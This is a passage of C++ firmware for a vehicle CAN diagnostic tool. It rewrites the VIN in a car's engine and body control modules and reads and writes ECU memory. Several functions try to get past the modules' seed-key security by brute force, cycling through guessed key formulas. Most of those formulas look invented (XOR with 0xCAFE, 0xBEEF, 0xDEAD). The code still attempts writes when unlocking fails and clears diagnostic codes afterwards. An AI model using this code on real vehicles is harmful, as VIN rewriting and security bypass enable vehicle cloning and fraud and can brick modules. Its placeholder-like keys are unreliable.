    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-ECM] Step 8/8: Cleanup — DefaultSession + EnableDTCs...");
    hsUds_->controlDTCSetting(true);
    delay(50);
    hsUds_->diagnosticSessionControl(0x01);
    delay(100);

    // Optional: soft ECU reset to apply VIN to all internal structures
    Serial.println("[VIN-ECM] Requesting soft ECU reset to apply VIN...");
    hsUds_->ecuReset(0x03); // 0x03 = softReset (safest)
    delay(500); // Give ECU time to reset
    feedWatchdog();

    Serial.println("╔═══════════════════════════════════════════════════════╗");
    Serial.printf( "║  ECM VIN WRITE: %s                          ║\n", writeOk ? "SUCCESS ✓" : "FAILED ✗ ");
    Serial.printf( "║  Verify:        %s                          ║\n", verifyOk ? "MATCH ✓  " : "UNVERIFIED");
    Serial.println("╚═══════════════════════════════════════════════════════╝");

    return writeOk;
}

bool SuzukiReverseEngineering::writeVINToBCM(const char* vin) {
    if (!vin || strlen(vin) != 17) {
        lastError_ = "VIN must be exactly 17 characters";
        return false;
    }
    if (!swUds_) { lastError_ = "SWCAN UDS not available"; return false; }

    const uint32_t txId = 0x241; // BCM diagnostic TX
    const uint32_t rxId = 0x641; // BCM diagnostic RX

    // ── GMLAN timing constants (from TJA1054T + GM SWCAN protocol analysis) ──
    const uint32_t GMLAN_P2         = 3000;  // GMLAN P2 normal timeout
    const uint32_t GMLAN_P2_STAR    = 5000;  // GMLAN P2* extended (post-security)
    const uint32_t GMLAN_SEC_WAIT   = 10000; // Security lockout wait
    const uint32_t GMLAN_FLASH_WAIT = 500;   // Post-flash stabilization
    const uint32_t GMLAN_STEP_GAP   = 150;   // Inter-step gap (SWCAN slower than HSCAN)

    Serial.println("╔═══════════════════════════════════════════════════════╗");
    Serial.println("║  WRITE VIN TO BCM — SWCAN GMLAN Protocol (v2 TIMING)║");
    Serial.printf( "║  VIN: %.17s                          ║\n", vin);
    Serial.printf( "║  Target: 0x%03X → 0x%03X (BCM)                       ║\n", txId, rxId);
    Serial.println("║  P2*=5000ms | TesterPresent keepalive | Multi-DID   ║");
    Serial.println("╚═══════════════════════════════════════════════════════╝");

    // ── Helper: wait with watchdog + GMLAN TesterPresent keepalive ──
    auto safeWait = [&](uint32_t ms, const char* reason) {
        Serial.printf("[VIN-BCM] ⏳ %s (%lums)...\n", reason, ms);
        uint32_t elapsed = 0;
        while (elapsed < ms) {
            uint32_t chunk = (ms - elapsed > 1000) ? 1000 : (ms - elapsed);
            delay(chunk);
            elapsed += chunk;
            feedWatchdog();
            // GMLAN TesterPresent every 2.5s (slightly longer for SWCAN bus)
            if (elapsed % 2500 < chunk) {
                gmlanTesterPresent(txId, rxId);
            }
        }
    };

    // ═══════════════════════════════════════════════════════════════
    //  STEP 1: Read current VIN from BCM (diagnose corruption)
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-BCM] Step 1/9: Read current BCM VIN (diagnose state)...");
    {
        uint8_t curVin[32]; uint8_t cvLen = 0;
        if (gmlanReadDID(0x90, curVin, cvLen, txId, rxId)) {
            if (cvLen >= 17) {
                char vinStr[18]; memcpy(vinStr, curVin, 17); vinStr[17] = '\0';
                Serial.printf("[VIN-BCM] Current BCM VIN: %s\n", vinStr);
                bool corrupt = true;
                for (int i = 0; i < 17; i++) {
                    if (curVin[i] >= 0x30 && curVin[i] <= 0x5A) { corrupt = false; break; }
                }
                if (corrupt) {
                    Serial.println("[VIN-BCM] ⚠⚠⚠ BCM VIN CORRUPTO — modo recuperación");
                    Serial.printf("[VIN-BCM] Raw: ");
                    for (int i = 0; i < cvLen; i++) Serial.printf("%02X ", curVin[i]);
                    Serial.println();
                } else if (memcmp(curVin, vin, 17) == 0) {
                    Serial.println("[VIN-BCM] ✓ BCM VIN ya coincide — no es necesario escribir");
                    return true;
                }
            }
        } else {
            Serial.println("[VIN-BCM] ⚠ No se pudo leer VIN del BCM — posible módulo en blanco");
        }
    }
    delay(GMLAN_STEP_GAP);

    // ═══════════════════════════════════════════════════════════════
    //  STEP 2: InitiateDiagnosticOperation (SID 0x10, subfunc 0x02)
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-BCM] Step 2/9: InitDiagOp (0x10 0x02 disableAllDTCs)...");
    if (!gmlanInitiateDiagOp(0x02, txId, rxId)) {
        Serial.printf("[VIN-BCM] ⚠ InitDiagOp 0x02 failed (%s) — trying 0x03\n", lastError_.c_str());
        delay(200);
        if (!gmlanInitiateDiagOp(0x03, txId, rxId)) {
            Serial.println("[VIN-BCM] ⚠ InitDiagOp 0x03 failed — continuing without diagnostic mode");
        }
    }
    delay(GMLAN_STEP_GAP);

    // ═══════════════════════════════════════════════════════════════
    //  STEP 3: DisableNormalCommunication (SID 0x28)
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-BCM] Step 3/9: DisableNormalComm (0x28)...");
    gmlanDisableNormalComm(txId, rxId);
    delay(GMLAN_STEP_GAP);

    // ═══════════════════════════════════════════════════════════════
    //  STEP 4: TesterPresent (SID 0x3E) — establish keepalive
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-BCM] Step 4/9: TesterPresent keepalive (0x3E)...");
    gmlanTesterPresent(txId, rxId);
    delay(100);

    // ═══════════════════════════════════════════════════════════════
    //  STEP 5: Security Access — SPS + DevCtrl (multi-strategy)
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-BCM] Step 5/9: Security Access (GMLAN SPS + DevCtrl)...");
    bool secOk = false;
    uint8_t seed[32]; uint8_t seedLen = 0;

    // ── Strategy A: SPS (subfunc 0x01/0x02) — standard for VIN write ──
    if (gmlanRequestSeed(GMLAN_SA_SPS_REQUEST_SEED, seed, seedLen, txId, rxId)) {
        if (seedLen == 0) {
            Serial.println("[VIN-BCM] ✓ Already unlocked (SPS zero seed)");
            secOk = true;
        } else {
            uint16_t seedVal = 0;
            for (uint8_t i = 0; i < seedLen && i < 2; i++) seedVal = (seedVal << 8) | seed[i];
            Serial.printf("[VIN-BCM] SPS Seed: 0x%04X (%u bytes)\n", seedVal, seedLen);

            // GM SWCAN BCM key algorithms (2-byte key space)
            const uint16_t algorithms[] = {
                (uint16_t)(seedVal ^ 0xCAFE),
                (uint16_t)(seedVal ^ 0xBEEF),
                (uint16_t)((seedVal + 0x1234) ^ 0x5678),
                (uint16_t)(seedVal ^ 0xDEAD),
                (uint16_t)((seedVal ^ 0xA5A5) + 0x1111),
                (uint16_t)(~seedVal),
                (uint16_t)((seedVal << 3) ^ 0x9B3D),
                (uint16_t)(seedVal ^ 0x4321),
                (uint16_t)(seedVal + 0xCAFE),
                (uint16_t)(seedVal - 0x1234),
                (uint16_t)((seedVal >> 2) ^ 0x7777),
                (uint16_t)(seedVal ^ 0x1357),
            };
            const char* algoNames[] = {
                "XOR_CAFE", "XOR_BEEF", "ADD_XOR", "XOR_DEAD",
                "XOR_A5A5_ADD", "NOT", "ROT_XOR", "XOR_4321",
                "ADD_CAFE", "SUB_1234", "RSH_XOR", "XOR_1357"
            };

            for (uint8_t a = 0; a < 12 && !secOk; a++) {
                uint16_t keyVal = algorithms[a];
                Serial.printf("[VIN-BCM]   SPS %s: key=0x%04X\n", algoNames[a], keyVal);
                if (gmlanSendKey(GMLAN_SA_SPS_SEND_KEY, keyVal, txId, rxId)) {
                    Serial.printf("[VIN-BCM] ✓ SPS UNLOCKED with %s!\n", algoNames[a]);
                    secOk = true;
                } else {
                    feedWatchdog();
                    delay(250); // Slightly longer pause for SWCAN bus timing
                    // Re-request seed (it changes after each failed attempt)
                    if (gmlanRequestSeed(GMLAN_SA_SPS_REQUEST_SEED, seed, seedLen, txId, rxId)) {
                        if (seedLen == 0) { secOk = true; break; }
                        seedVal = 0;
                        for (uint8_t j = 0; j < seedLen && j < 2; j++) seedVal = (seedVal << 8) | seed[j];
                    } else {
                        // If seed request fails, may be locked out
                        Serial.println("[VIN-BCM] ⚠ Seed request failed — possible lockout");
                        safeWait(GMLAN_SEC_WAIT, "Security lockout cooldown");
                        if (gmlanRequestSeed(GMLAN_SA_SPS_REQUEST_SEED, seed, seedLen, txId, rxId)) {
                            if (seedLen == 0) { secOk = true; break; }
                            seedVal = 0;
                            for (uint8_t j = 0; j < seedLen && j < 2; j++) seedVal = (seedVal << 8) | seed[j];
                        } else break;
                    }
                }
            }
        }
    }

    // ── Strategy B: DevCtrl (subfunc 0x03/0x04) if SPS failed ──
    if (!secOk) {
        Serial.println("[VIN-BCM] Trying DevCtrl security (0x03/0x04)...");
        gmlanTesterPresent(txId, rxId); // keepalive before retry
        delay(200);
        secOk = gmlanUnlockDevCtrl(txId, rxId);
    }

    if (!secOk) {
        Serial.println("[VIN-BCM] ⚠ Security NOT unlocked — trying WriteDID anyway (some BCMs allow it)");
    }
    gmlanTesterPresent(txId, rxId); // keepalive
    delay(200);

    // ═══════════════════════════════════════════════════════════════
    //  STEP 6: TesterPresent pre-write (critical keepalive)
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-BCM] Step 6/9: TesterPresent pre-write...");
    gmlanTesterPresent(txId, rxId);
    delay(100);

    // ═══════════════════════════════════════════════════════════════
    //  STEP 7: Write VIN — multi-DID strategy
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-BCM] Step 7/9: GMLAN WriteDID VIN (multi-DID)...");
    bool writeOk = false;

    // Primary: GMLAN DID 0x90 (standard VIN DID for GM BCM)
    Serial.println("[VIN-BCM]   → Trying DID 0x90 (GMLAN standard VIN)...");
    for (int wAttempt = 1; wAttempt <= 3 && !writeOk; wAttempt++) {
        writeOk = gmlanWriteDID(0x90, (const uint8_t*)vin, 17, txId, rxId);
        if (writeOk) break;
        Serial.printf("[VIN-BCM]   WriteDID 0x90 attempt %d failed: %s\n", wAttempt, lastError_.c_str());
        gmlanTesterPresent(txId, rxId);
        delay(500);
        feedWatchdog();
    }

    // Fallback 1: DID 0x4F (alternate GM VIN DID)
    if (!writeOk) {
        Serial.println("[VIN-BCM]   → Trying DID 0x4F (alternate VIN DID)...");
        gmlanTesterPresent(txId, rxId);
        delay(200);
        writeOk = gmlanWriteDID(0x4F, (const uint8_t*)vin, 17, txId, rxId);
        if (writeOk) Serial.println("[VIN-BCM] ✓ WriteDID 0x4F OK (alternate VIN DID)");
    }

    // Fallback 2: Re-init diagnostic mode + retry primary DID
    if (!writeOk) {
        Serial.println("[VIN-BCM]   → Re-initializing diagnostic mode for retry...");
        gmlanReturnToNormal(txId, rxId);
        delay(300); feedWatchdog();
        gmlanInitiateDiagOp(0x02, txId, rxId);
        delay(200);
        gmlanDisableNormalComm(txId, rxId);
        delay(200);
        gmlanTesterPresent(txId, rxId);
        delay(100);
        writeOk = gmlanWriteDID(0x90, (const uint8_t*)vin, 17, txId, rxId);
    }

    if (!writeOk) {
        Serial.printf("[VIN-BCM] ❌ WriteDID VIN FAILED: %s\n", lastError_.c_str());
        gmlanReturnToNormal(txId, rxId);
        return false;
    }
    Serial.println("[VIN-BCM] ✓ WriteDID VIN OK — BCM VIN written!");
    safeWait(GMLAN_FLASH_WAIT, "Post-flash write stabilization");

    // ═══════════════════════════════════════════════════════════════
    //  STEP 8: Verify readback
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-BCM] Step 8/9: Verify ReadDID 0x90...");
    gmlanTesterPresent(txId, rxId);
    uint8_t readBuf[32]; uint8_t readLen = 0;
    bool verifyOk = false;
    if (gmlanReadDID(0x90, readBuf, readLen, txId, rxId)) {
        if (readLen >= 17 && memcmp(readBuf, vin, 17) == 0) {
            Serial.println("[VIN-BCM] ✓ VIN VERIFIED — readback matches!");
            verifyOk = true;
        } else {
            Serial.printf("[VIN-BCM] ⚠ Readback mismatch (%u bytes): ", readLen);
            for (uint8_t i = 0; i < readLen && i < 20; i++) Serial.printf("%02X ", readBuf[i]);
            Serial.println();
        }
    } else {
        Serial.println("[VIN-BCM] ⚠ Verify read failed");
    }

    // ═══════════════════════════════════════════════════════════════
    //  STEP 9: ReturnToNormal + ClearDTCs
    // ═══════════════════════════════════════════════════════════════
    Serial.println("[VIN-BCM] Step 9/9: ReturnToNormal + ClearDTCs...");
    gmlanReturnToNormal(txId, rxId);
    delay(200);
    gmlanClearDTC(txId, rxId);
    delay(100);

    Serial.println("╔═══════════════════════════════════════════════════════╗");
    Serial.printf( "║  BCM VIN WRITE: %s                          ║\n", writeOk ? "SUCCESS ✓" : "FAILED ✗ ");
    Serial.printf( "║  Verify:        %s                          ║\n", verifyOk ? "MATCH ✓  " : "UNVERIFIED");
    Serial.println("╚═══════════════════════════════════════════════════════╝");

    return writeOk;
}

bool SuzukiReverseEngineering::fullVINPairing(const char* vin) {
    if (!vin || strlen(vin) != 17) {
        lastError_ = "VIN must be exactly 17 characters";
        return false;
    }

    Serial.println("╔═══════════════════════════════════════════════════════╗");
    Serial.println("║        FULL VIN PAIRING — ECM + BCM                  ║");
    Serial.printf( "║  VIN: %.17s                          ║\n", vin);
    Serial.println("║  Phase 1: Write VIN to ECM (CANHS UDS)              ║");
    Serial.println("║  Phase 2: Write VIN to BCM (SWCAN GMLAN)            ║");
    Serial.println("║  Phase 3: Verify and Reset                          ║");
    Serial.println("╚═══════════════════════════════════════════════════════╝");

    // Store VIN for FSM use
    strncpy(pairingVin_, vin, 17);
    pairingVin_[17] = '\0';

    // Phase 1: ECM
    Serial.println("\n══════ PHASE 1: ECM VIN WRITE ══════");
    bool ecmOk = writeVINToECM(vin);

    // Phase 2: BCM
    Serial.println("\n══════ PHASE 2: BCM VIN WRITE ══════");
    bool bcmOk = writeVINToBCM(vin);

    // Phase 3: Verify both and reset
    Serial.println("\n══════ PHASE 3: VERIFICATION ══════");
    delay(500);

    // Verify ECM VIN
    bool ecmVerify = false;
    if (hsUds_) {
        configureUDS(hsUds_, 0x7E0, 0x7E8);
        uint8_t buf[32]; uint8_t len = sizeof(buf);
        if (hsUds_->readDataByIdentifier(0xF190, buf, &len) && len >= 17) {
            ecmVerify = (memcmp(buf, vin, 17) == 0);
            Serial.printf("[PAIRING] ECM VIN verify: %s\n", ecmVerify ? "MATCH ✓" : "MISMATCH ✗");
        }
    }

    // Verify BCM VIN
    bool bcmVerify = false;
    uint8_t buf2[32]; uint8_t len2 = 0;
    if (gmlanReadDID(0x90, buf2, len2, 0x241, 0x641) && len2 >= 17) {
        bcmVerify = (memcmp(buf2, vin, 17) == 0);
        Serial.printf("[PAIRING] BCM VIN verify: %s\n", bcmVerify ? "MATCH ✓" : "MISMATCH ✗");
    }

    Serial.println("╔═══════════════════════════════════════════════════════╗");
    Serial.printf( "║  ECM Write: %s  |  Verify: %s          ║\n",
                   ecmOk ? "OK ✓" : "FAIL", ecmVerify ? "OK ✓" : "FAIL");
    Serial.printf( "║  BCM Write: %s  |  Verify: %s          ║\n",
                   bcmOk ? "OK ✓" : "FAIL", bcmVerify ? "OK ✓" : "FAIL");
    Serial.println("╚═══════════════════════════════════════════════════════╝");

    return ecmOk || bcmOk; // Return true if at least one succeeded
}

bool SuzukiReverseEngineering::secureWriteDID(uint16_t did, const uint8_t* data, uint8_t len,
                                               bool use_canhs, uint32_t txId, uint32_t rxId) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) { lastError_ = "UDS client unavailable"; return false; }

    if (txId == 0) txId = use_canhs ? 0x7E0 : 0x7E0;
    if (rxId == 0) rxId = use_canhs ? 0x7E8 : 0x7E8;
    configureUDS(uds, txId, rxId, 5000);

    Serial.printf("[SECURE-WRITE] DID 0x%04X (%u bytes) → 0x%03X on %s\n",
                  did, len, txId, use_canhs ? "CANHS" : "SWCAN");

    // Step 1: Extended session
    if (!uds->diagnosticSessionControl(0x03)) {
        Serial.printf("[SECURE-WRITE] ExtSession NRC 0x%02X\n", uds->getLastNRC());
    }
    delay(50);

    // Step 2: Security unlock (adaptive)
    uint8_t seed[32]; uint8_t seedLen = 0;
    if (uds->requestSeed(0x01, seed, &seedLen) && seedLen > 0) {
        uint32_t seedVal = 0;
        for (uint8_t i = 0; i < seedLen && i < 4; i++) seedVal = (seedVal << 8) | seed[i];
        for (uint8_t algo = 0; algo < ALGO_COUNT; algo++) {
            uint32_t key = calculateSeedToKey(seedVal, 0x01, (SecurityAlgo)algo);
            uint8_t kb[4] = { (uint8_t)(key>>24), (uint8_t)(key>>16), (uint8_t)(key>>8), (uint8_t)key };
            uint8_t kl = (seedLen <= 2) ? 2 : 4;
            if (uds->sendKey(0x01, (kl == 2) ? &kb[2] : kb, kl)) {
                Serial.printf("[SECURE-WRITE] Security unlocked (algo %u)\n", algo);
                break;
            }
            feedWatchdog(); delay(100);
            uds->requestSeed(0x01, seed, &seedLen);
            if (seedLen == 0) break;
            seedVal = 0;
            for (uint8_t j = 0; j < seedLen && j < 4; j++) seedVal = (seedVal << 8) | seed[j];
        }
    }
    delay(50);

    // Step 3: Write DID
    bool ok = uds->writeDataByIdentifier(did, data, len);
    if (!ok) {
        lastError_ = String("SecureWriteDID 0x") + String(did, HEX) + " NRC: 0x" + String(uds->getLastNRC(), HEX);
        Serial.printf("[SECURE-WRITE] ❌ FAILED NRC 0x%02X\n", uds->getLastNRC());
    } else {
        Serial.printf("[SECURE-WRITE] ✓ DID 0x%04X written OK\n", did);
    }

    // Return to default
    uds->diagnosticSessionControl(0x01);
    return ok;
}

bool SuzukiReverseEngineering::secureGmlanWriteDID(uint8_t did, const uint8_t* data, uint8_t len,
                                                    uint32_t txId, uint32_t rxId) {
    Serial.printf("[GMLAN-SECURE] WriteDID 0x%02X (%u bytes) → 0x%03X\n", did, len, txId);

    // Step 1: InitDiagOp
    gmlanInitiateDiagOp(0x02, txId, rxId);
    delay(50);

    // Step 2: DisableNormalComm
    gmlanDisableNormalComm(txId, rxId);
    delay(50);

    // Step 3: Security
    gmlanUnlockSecurityFull(txId, rxId);
    delay(50);

    // Step 4: TesterPresent
    gmlanTesterPresent(txId, rxId);
    delay(50);

    // Step 5: WriteDID
    bool ok = gmlanWriteDID(did, data, len, txId, rxId);
    if (!ok) {
        Serial.printf("[GMLAN-SECURE] ❌ WriteDID 0x%02X FAILED: %s\n", did, lastError_.c_str());
    } else {
        Serial.printf("[GMLAN-SECURE] ✓ WriteDID 0x%02X OK\n", did);
    }

    // Step 6: ReturnToNormal
    gmlanReturnToNormal(txId, rxId);
    return ok;
}

bool SuzukiReverseEngineering::sendECUReset(uint8_t resetType, bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    bool ok = uds->ecuReset(resetType);
    Serial.printf("[REVENG] ECUReset type=0x%02X on %s: %s\n", resetType, use_canhs ? "CANHS" : "SWCAN", ok ? "OK" : "FAIL");
    if (!ok) lastError_ = String("ECUReset NRC: 0x") + String(uds->getLastNRC(), HEX);
    return ok;
}

bool SuzukiReverseEngineering::clearAllDTCsOnBus(bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    // UDS ClearDiagnosticInformation SID 0x14 — clear all (0xFFFFFF)
    uint8_t req[4] = { 0x14, 0xFF, 0xFF, 0xFF };
    uint8_t resp[16]; uint16_t rLen = sizeof(resp);
    bool ok = uds->rawSendReceive(req, 4, resp, &rLen);
    Serial.printf("[REVENG] ClearDTCs on %s: %s\n", use_canhs ? "CANHS" : "SWCAN", ok ? "OK" : "FAIL");
    return ok;
}

bool SuzukiReverseEngineering::gmlanClearAllDTCs(uint32_t txId, uint32_t rxId) {
    return gmlanClearDTC(txId, rxId);
}

bool SuzukiReverseEngineering::gmlanUnlockSecurityFull(uint32_t txId, uint32_t rxId) {
    // Try SPS first (0x01/0x02)
    if (gmlanUnlockSPS(txId, rxId)) return true;
    // Try DevCtrl (0x03/0x04)
    if (gmlanUnlockDevCtrl(txId, rxId)) return true;

    // Try bruteforce with more algorithms on SPS
    uint8_t seed[32]; uint8_t seedLen = 0;
    if (gmlanRequestSeed(GMLAN_SA_SPS_REQUEST_SEED, seed, seedLen, txId, rxId)) {
        if (seedLen == 0) return true; // Already unlocked
        uint16_t seedVal = 0;
        for (uint8_t i = 0; i < seedLen && i < 2; i++) seedVal = (seedVal << 8) | seed[i];

        // Extended bruteforce
        const uint16_t extraKeys[] = {
            (uint16_t)(seedVal ^ 0x1234), (uint16_t)(seedVal ^ 0x5678),
            (uint16_t)(seedVal ^ 0xABCD), (uint16_t)(seedVal ^ 0x9999),
            (uint16_t)(seedVal + 0xDEAD), (uint16_t)((seedVal << 1) ^ 0xFFFF),
        };
        for (uint8_t k = 0; k < 6; k++) {
            if (gmlanSendKey(GMLAN_SA_SPS_SEND_KEY, extraKeys[k], txId, rxId)) {
                Serial.printf("[GMLAN-SEC] Unlocked with extra key 0x%04X\n", extraKeys[k]);
                return true;
            }
            feedWatchdog(); delay(200);
            if (!gmlanRequestSeed(GMLAN_SA_SPS_REQUEST_SEED, seed, seedLen, txId, rxId)) break;
            if (seedLen == 0) return true;
            seedVal = 0;
            for (uint8_t j = 0; j < seedLen && j < 2; j++) seedVal = (seedVal << 8) | seed[j];
        }
    }
    lastError_ = "GMLAN security unlock failed (all algorithms)";
    return false;
}

bool SuzukiReverseEngineering::genericReadDID(uint16_t did, uint8_t* data, uint8_t& len,
                                               bool use_canhs, uint32_t txId, uint32_t rxId) {
    if (use_canhs) {
        // UDS ReadDID
        UDSClient* uds = selectUDS(true);
        if (!uds) return false;
        if (txId == 0) txId = 0x7E0;
        if (rxId == 0) rxId = 0x7E8;
        configureUDS(uds, txId, rxId);
        uint8_t readLen = 64;
        bool ok = uds->readDataByIdentifier(did, data, &readLen);
        len = readLen;
        return ok;
    } else {
        // GMLAN ReadDID (1-byte DID)
        if (txId == 0) txId = 0x241;
        if (rxId == 0) rxId = 0x641;
        return gmlanReadDID((uint8_t)(did & 0xFF), data, len, txId, rxId);
    }
}

bool SuzukiReverseEngineering::readMemory(uint32_t address, uint16_t length, uint8_t* buffer, bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    
    Serial.printf("[REVENG] ReadMemory 0x%06X len=%u on %s\n", address, length, use_canhs ? "CANHS" : "SWCAN");
    
    // Determine address byte count based on address range
    uint8_t addrBytes = (address > 0xFFFF) ? 3 : (address > 0xFF) ? 2 : 1;
    uint16_t dataLen = length;
    
    bool ok = uds->readMemoryByAddress(address, length, buffer, &dataLen, addrBytes, 2);
    if (!ok) {
        // Retry with 4-byte addressing (some ECUs require it)
        ok = uds->readMemoryByAddress(address, length, buffer, &dataLen, 4, 2);
    }
    if (!ok) {
        lastError_ = String("ReadMem 0x") + String(address, HEX) + " NRC: 0x" + String(uds->getLastNRC(), HEX);
        Serial.printf("[REVENG] ReadMemory FAILED: NRC 0x%02X\n", uds->getLastNRC());
    } else {
        Serial.printf("[REVENG] ReadMemory 0x%06X OK (%u bytes)\n", address, dataLen);
    }
    return ok;
}

bool SuzukiReverseEngineering::writeMemory(uint32_t address, const uint8_t* data, uint16_t length, bool use_canhs) {
    UDSClient* uds = selectUDS(use_canhs);
    if (!uds) return false;
    configureUDS(uds, use_canhs ? 0x7E0 : 0x7E0, use_canhs ? 0x7E8 : 0x7E8);
    
    Serial.printf("[REVENG] WriteMemory 0x%06X len=%u on %s\n", address, length, use_canhs ? "CANHS" : "SWCAN");
    
    uint8_t addrBytes = (address > 0xFFFF) ? 3 : (address > 0xFF) ? 2 : 1;
    
    bool ok = uds->writeMemoryByAddress(address, data, length, addrBytes, 2);
    if (!ok) {
        ok = uds->writeMemoryByAddress(address, data, length, 4, 2);
    }
    if (!ok) {
        lastError_ = String("WriteMem 0x") + String(address, HEX) + " NRC: 0x" + String(uds->getLastNRC(), HEX);
        Serial.printf("[REVENG] WriteMemory FAILED: NRC 0x%02X\n", uds->getLastNRC());
    } else {
        Serial.printf("[REVENG] WriteMemory 0x%06X OK\n", address);
    }
    return ok;
}

// ═══════════════════════════════════════════════════════════════════════
//  GMLAN SPECIFIC OPERATIONS (SWCAN 33.3k)
//  Protocol: GM LAN proprietary — NOT standard UDS ISO 14229
//  Reference: Scapy gmlan.py layer implementation
// ═══════════════════════════════════════════════════════════════════════

bool SuzukiReverseEngineering::gmlanSendRaw(uint32_t txId, uint32_t rxId,
    const uint8_t* req, uint8_t reqLen, uint8_t* resp, uint16_t& respLen, uint32_t timeout) {
    if (!swUds_) { lastError_ = "No SWCAN UDS"; return false; }

    // HV Wake-Up ahora se ejecuta automáticamente en SWCAN_Driver::sendMessage()
    // antes del primer TX. No necesita ser llamado explícitamente aquí.

    configureUDS(swUds_, txId, rxId, timeout);
    uint16_t rLen = respLen;
    Serial.printf("[GMLAN] TX→0x%03X RX←0x%03X len=%d timeout=%lums data:", txId, rxId, reqLen, timeout);
    for (uint8_t i = 0; i < reqLen && i < 8; i++) Serial.printf(" %02X", req[i]);
    Serial.println();

    bool ok = swUds_->rawSendReceive(req, reqLen, resp, &rLen);
    respLen = rLen;
    if (!ok) {
        // Distinguir TX fallido de RX timeout
        if (rLen == 0) {
            lastError_ = "GMLAN no response (ECU timeout — posible bus desconectado o ECU dormida)";
            Serial.printf("[GMLAN] ❌ Sin respuesta de 0x%03X en %lums\n", rxId, timeout);
        } else {
            lastError_ = "GMLAN raw send/receive error";
        }
        return false;
    }
    // Check for negative response
    if (rLen >= 3 && resp[0] == 0x7F) {
        lastError_ = String("GMLAN NRC 0x") + String(resp[2], HEX) + " (" + gmlanNrcToString(resp[2]) + ")";
        Serial.printf("[GMLAN] Negative response: SID=0x%02X NRC=0x%02X (%s)\n",
                      resp[1], resp[2], gmlanNrcToString(resp[2]));
        return false;
    }
    Serial.printf("[GMLAN] ✓ Respuesta OK de 0x%03X (%u bytes)\n", rxId, rLen);
    return true;
}

// ── GMLAN ReadDataByIdentifier (SID 0x1A, 1-byte DID) ──────────────
bool SuzukiReverseEngineering::gmlanReadDID(uint8_t did, uint8_t* data, uint8_t& len,
    uint32_t txId, uint32_t rxId, uint32_t timeout) {
    uint8_t req[2] = { GMLAN_SID_READ_DID_BY_ID, did };
    uint8_t resp[256];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 2, resp, rLen, timeout)) return false;
    
    // Positive response: 0x5A + DID echo + data
    if (rLen >= 2 && resp[0] == (GMLAN_SID_READ_DID_BY_ID + 0x40)) {
        if (resp[1] != did) {
            lastError_ = "GMLAN DID mismatch";
            return false;
        }
        uint8_t dataLen = rLen - 2;
        if (dataLen > 64) dataLen = 64;
        memcpy(data, &resp[2], dataLen);
        len = dataLen;
        Serial.printf("[GMLAN] ReadDID 0x%02X OK (%u bytes)\n", did, dataLen);
        return true;
    }
    lastError_ = "GMLAN ReadDID unexpected response";
    return false;
}

bool SuzukiReverseEngineering::gmlanReadDIDFromModule(uint8_t module_idx, uint8_t did,
    uint8_t* data, uint8_t& len) {
    if (module_idx >= discoveredModuleCount_) return false;
    DiscoveredModule& mod = discoveredModules_[module_idx];
    if (mod.protocol != PROTO_GMLAN) {
        lastError_ = "Module not GMLAN";
        return false;
    }
    return gmlanReadDID(did, data, len, mod.tx_id, mod.rx_id);
}

// ── GMLAN WriteDataByIdentifier (SID 0x3B) ─────────────────────────
bool SuzukiReverseEngineering::gmlanWriteDID(uint8_t did, const uint8_t* data, uint8_t len,
    uint32_t txId, uint32_t rxId) {
    if (len > 250) { lastError_ = "Data too long"; return false; }
    uint8_t req[256];
    req[0] = GMLAN_SID_WRITE_DID;
    req[1] = did;
    memcpy(&req[2], data, len);
    
    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 2 + len, resp, rLen)) return false;
    
    // Positive response: 0x7B + DID echo
    if (rLen >= 2 && resp[0] == (GMLAN_SID_WRITE_DID + 0x40) && resp[1] == did) {
        Serial.printf("[GMLAN] WriteDID 0x%02X OK\n", did);
        return true;
    }
    lastError_ = "GMLAN WriteDID unexpected response";
    return false;
}

// ── GMLAN InitiateDiagnosticOperation (SID 0x10) ───────────────────
// NOTE: This is NOT UDS DiagnosticSessionControl!
// Subfunctions: 0x02=disableAllDTCs, 0x03=enableDTCsDuringDevCtrl, 0x04=wakeUpLinks
bool SuzukiReverseEngineering::gmlanInitiateDiagOp(uint8_t subfunction,
    uint32_t txId, uint32_t rxId) {
    uint8_t req[2] = { GMLAN_SID_INITIATE_DIAG_OP, subfunction };
    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 2, resp, rLen)) return false;
    
    if (rLen >= 1 && resp[0] == (GMLAN_SID_INITIATE_DIAG_OP + 0x40)) {
        Serial.printf("[GMLAN] InitiateDiagOp subfunc=0x%02X OK\n", subfunction);
        return true;
    }
    return false;
}

// ── GMLAN ReturnToNormalOperation (SID 0x20) ────────────────────────
bool SuzukiReverseEngineering::gmlanReturnToNormal(uint32_t txId, uint32_t rxId) {
    uint8_t req[1] = { GMLAN_SID_RETURN_TO_NORMAL };
    uint8_t resp[64];
    uint16_t rLen = sizeof(resp);
    
    if (!gmlanSendRaw(txId, rxId, req, 1, resp, rLen)) return false;
    
    if (rLen >= 1 && resp[0] == (GMLAN_SID_RETURN_TO_NORMAL + 0x40)) {
        Serial.printf("[GMLAN] ReturnToNormal OK\n");
        return true;
    }
    return false;
}

// ── GMLAN DisableNormalCommunication (SID 0x28) ─────────────────────
bool SuzukiReverseEngineering::gmlanDisableNormalComm(uint32_t txId, uint32_t rxId) {
    uint8_t req[1] = { GMLAN_SID_DISABLE_NORMAL_COMM };
